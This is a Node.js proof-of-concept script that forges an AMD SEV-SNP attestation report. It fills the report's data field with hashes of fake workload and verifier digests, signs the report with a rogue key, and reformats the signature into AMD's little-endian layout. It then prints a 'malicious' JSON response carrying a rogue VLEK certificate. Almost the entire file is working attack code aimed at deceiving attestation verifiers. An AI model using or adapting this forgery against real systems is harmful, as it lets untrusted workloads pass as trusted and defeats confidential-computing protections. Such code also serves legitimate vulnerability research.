const crypto = require('crypto');
const fs = require('fs');

// Inputs: These are the fake values the attacker wants the verifier to accept
const FAKE_WORKLOAD = "sha256:deadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef";
const FAKE_VERIFIER = "sha256:cafebabecafebabecafebabecafebabecafebabecafebabecafebabecafebabe";
const NONCE = process.argv[2] || "12345"; // Provide the nonce the verifier is requesting
const COSIGN_PUB_PATH = './cosign.pub'; // Attacker needs a copy of the public key being verified

// 1. Read Attacker's Rogue Keys
const rogueKeyPem = fs.readFileSync('rogue_key.pem', 'utf8');
const rogueCertDer = fs.readFileSync('rogue_vlek.der');
const cosignPub = fs.readFileSync(COSIGN_PUB_PATH, 'utf8');

// 2. Compute the exact REPORT_DATA the verifier expects
const pubKeyHash = crypto.createHash('sha256').update(cosignPub).digest('hex');
const combined = FAKE_WORKLOAD + FAKE_VERIFIER + pubKeyHash + NONCE;
const expectedReportDataHash = crypto.createHash('sha256').update(combined).digest();

// 3. Construct a fake SEV-SNP Report Buffer (1184 bytes, zeroed out)
const fakeReport = Buffer.alloc(1184, 0);

// Place the duplicated hash into the REPORT_DATA section (Offset 0x50 to 0x90)
expectedReportDataHash.copy(fakeReport, 0x50);
expectedReportDataHash.copy(fakeReport, 0x50 + 32);

// 4. Sign the first 0x2A0 bytes of the report with the rogue key
const dataToSign = fakeReport.subarray(0, 0x2A0);
const sign = crypto.createSign('SHA384');
sign.update(dataToSign);
sign.end();
const derSignature = sign.sign(rogueKeyPem);

// 5. Extract R and S from the ASN.1 DER signature and convert to AMD's Little-Endian format
function extractAndFormatRS(derSig) {
    let offset = 2; // Skip 0x30 and length
    if (derSig[1] === 0x81) offset = 3;

    offset += 1; // Skip 0x02 (Integer tag for R)
    const rLen = derSig[offset++];
    let r = derSig.subarray(offset, offset + rLen);
    offset += rLen;

    offset += 1; // Skip 0x02 (Integer tag for S)
    const sLen = derSig[offset++];
    let s = derSig.subarray(offset, offset + sLen);

    // Remove leading ASN.1 zero-padding if present
    if (r.length > 48 && r[0] === 0x00) r = r.subarray(1);
    if (s.length > 48 && s[0] === 0x00) s = s.subarray(1);

    // Pad to 72 bytes (Big-Endian) then reverse to Little-Endian for AMD format
    const r72 = Buffer.alloc(72, 0);
    const s72 = Buffer.alloc(72, 0);
    r.copy(r72, 72 - r.length);
    s.copy(s72, 72 - s.length);

    return { rLE: r72.reverse(), sLE: s72.reverse() };
}

const { rLE, sLE } = extractAndFormatRS(derSignature);

// 6. Inject the Little-Endian signature into the AMD Report structure (Offset 0x2A0)
rLE.copy(fakeReport, 0x2A0);
sLE.copy(fakeReport, 0x2A0 + 72);

// 7. Generate the malicious API Response
const maliciousPayload = {
    workload_digest: FAKE_WORKLOAD,
    verifier_digest: FAKE_VERIFIER,
    nonce: NONCE,
    snp_report: fakeReport.toString('base64'),
    vlek_cert: rogueCertDer.toString('base64'),
    timestamp: new Date().toISOString()
};

console.log(JSON.stringify(maliciousPayload, null, 2));